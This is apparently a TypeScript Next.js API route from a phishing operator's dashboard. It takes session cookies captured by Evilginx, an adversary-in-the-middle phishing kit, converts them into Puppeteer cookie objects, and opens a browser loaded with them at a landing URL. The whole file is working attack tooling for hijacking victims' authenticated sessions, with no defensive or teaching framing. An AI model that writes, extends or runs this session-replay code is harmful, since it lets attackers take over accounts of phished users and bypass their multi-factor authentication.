import { NextResponse } from 'next/server';
import puppeteer, { CookieParam } from 'puppeteer';
import path from 'path';
import fs from 'fs/promises';

// Define the base directory for all session profiles
const profilesDir = path.join(process.cwd(), 'puppeteer-profiles');

// Helper to map Evilginx SameSite integer to Puppeteer's string value
const getSameSiteValue = (sameSite: number | string | undefined): CookieParam['sameSite'] => {
  switch (sameSite) {
    case 1:
    case 'Lax':
      return 'Lax';
    case 2:
    case 'Strict':
      return 'Strict';
    case 3:
    case 4:
    case 'None':
    case 'no_restriction':
      return 'None';
    default:
      return undefined;
  }
};

/**
 * Handles POST requests to launch a Puppeteer browser instance for a specific session.
 */
export async function POST(request: Request) {
  try {
    const { session } = await request.json();
    const { session_id, tokens, landing_url } = session;

    if (!session_id) {
      return NextResponse.json({ message: 'Session ID is required' }, { status: 400 });
    }

    const userDataDir = path.join(profilesDir, session_id);
    await fs.mkdir(userDataDir, { recursive: true });

    // ==> FIX: Increased timeout to 60 seconds
    const browser = await puppeteer.launch({
      headless: false,
      userDataDir: userDataDir,
      args: ['--disable-dev-shm-usage'],
      timeout: 60000, // 60 seconds
    });

    const page = (await browser.pages())[0];

    if (tokens && Object.keys(tokens).length > 0) {
      const cookiesToSet: CookieParam[] = [];
      
      Object.entries(tokens).forEach(([domainKey, domainTokens]: [string, any]) => {
        if (typeof domainTokens === 'object' && domainTokens !== null) {
          Object.values(domainTokens).forEach((tokenObj: any) => {
            cookiesToSet.push({
              name: tokenObj.Name,
              value: tokenObj.Value,
              domain: domainKey,
              path: tokenObj.Path || '/',
              secure: !!tokenObj.Secure,
              httpOnly: !!tokenObj.HttpOnly,
              sameSite: getSameSiteValue(tokenObj.SameSite),
            });
          });
        }
      });

      if (cookiesToSet.length > 0) {
        await page.setCookie(...cookiesToSet);
      }
    }

    await page.goto(landing_url || 'https://www.google.com', { waitUntil: 'networkidle2' });

    return NextResponse.json({ message: `Browser launched for session ${session_id}` });
  } catch (error) {
    console.error("Error launching Puppeteer:", error);
    return NextResponse.json({ message: 'Error launching browser' }, { status: 500 });
  }
}